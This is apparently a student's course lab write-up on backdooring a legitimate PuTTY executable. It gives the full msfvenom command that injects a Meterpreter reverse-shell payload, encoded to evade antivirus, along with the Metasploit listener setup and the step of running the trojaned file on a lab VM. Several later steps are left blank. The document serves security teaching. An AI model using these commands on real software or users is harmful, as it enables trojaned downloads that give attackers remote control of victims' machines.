## [😱Main DOC 😱](https://github.com/sophialevasseur/SEC-335/wiki/Week-5-%E2%80%90-Initial-Access-and-Execution)

<img width="471" height="107" alt="image" src="https://github.com/user-attachments/assets/ddbddccd-a363-4596-81e3-4e84122a0e3f" />

# 🌲Steps🌲

## 🌹Windows🌹  
### ⚡1. Download several legitimate Windows executables you would use regularly (e.g., PuTTY, WinSCP, or apps from PortableApps.com)⚡
* Download PuTTy, save to Desktop, and transfer PuTTy to Kali
   * https://apps.microsoft.com/detail/xpfnzksklbp7rj?hl=en-US&gl=US 
<img width="322" height="218" alt="image" src="https://github.com/user-attachments/assets/0db8915c-bb63-458c-856d-ad26b7f05ab5" />

***
<img width="218" height="142" alt="image" src="https://github.com/user-attachments/assets/e267c0a8-c8b2-4b7f-b279-131c012d9166" />

## 🌹Kali🌹 
### ⚡1.5 Prep the transfer⚡
* `cd /Desktop`
* `python3 -m uploadserver 8000`
<img width="395" height="143" alt="image" src="https://github.com/user-attachments/assets/7bd11368-f350-4eca-9a1f-07dcc8b8b411" />

## 🌹Windows🌹  
### ⚡1.75 Send PuTTy over⚡
* `curl.exe -X POST http://10.0.17.49:8080/upload -F "files=@C:\Users\champuser\Desktop\putty.exe"`


### ⚡ 2. Locate a resource on backdooring EXE files with msfvenom to understand the technique⚡
   * [Backdooring EXE Files](https://www.offsec.com/metasploit-unleashed/backdooring-exe-files/)

## 🌹Kali🌹  
### ⚡3. Use msfvenom to embed a Meterpreter payload into the executable⚡
* Use msfvenom to inject a meterpreter reverse payload into our executable, encode it three times using shikata_ga_nai and save the backdoored file into our webroot directory.
   * `msfvenom -a x86 --platform windows -x putty.exe -k -p windows/meterpreter/reverse_tcp lhost=10.0.17.49 lport=4444 -e x86/shikata_ga_nai -i 3 -b "\x00" -f exe -o puttyX.exe`


### ⚡4. Set up your Metasploit listener to receive the connection⚡
* Since we have selected a reverse meterpreter payload, we need to setup the exploit handler to handle the connection back to our attacking machine.
   * msf > `use exploit/multi/handler`
   * msf exploit(handler) > `set PAYLOAD windows/meterpreter/reverse_tcp`
   * msf exploit(handler) > `set LHOST 10.0.17.49`
   * msf exploit(handler) > `set LPORT 4444`
   * msf exploit(handler) > `exploit -j`

## 🌹Windows🌹  
### ⚡5. Execute the backdoored program on your Windows 10 VM⚡
* `.\puttyX.exe`


### ⚡6. Verify that a Meterpreter session is established⚡



### ⚡7. Verify that the original program still functions normally for the end user⚡



### ⚡8. Kill the session and restart the listener for subsequent tasks⚡




<img width="474" height="91" alt="image" src="https://github.com/user-attachments/assets/e27aab2a-c043-4b1e-92e5-1031036ce308" />

# 💯Submission 💯
<img width="476" height="222" alt="image" src="https://github.com/user-attachments/assets/a46bfa20-3f98-4f7c-9fe0-c44139df3a50" />

* Submit a video showing:
   * the Metasploit commands used to embed the payload, 
   * the Meterpreter session being established when executing the backdoored program, 
   * the original program still functions correctly (for example, if you backdoor putty, then show that it can still connect to an SSH server). 
   * an explanation of how this technique achieves persistence and evasion, and 
   * the MITRE ATT&CK technique ID. 

### ❓Questions to Answer❓
1. Why is it difficult for antivirus software to detect backdoored executables? 
   * 
2. How could an attacker distribute a backdoored executable at scale?
   * 
3. What is the risk of using unsigned or unverified software from third-party sources?
   * 

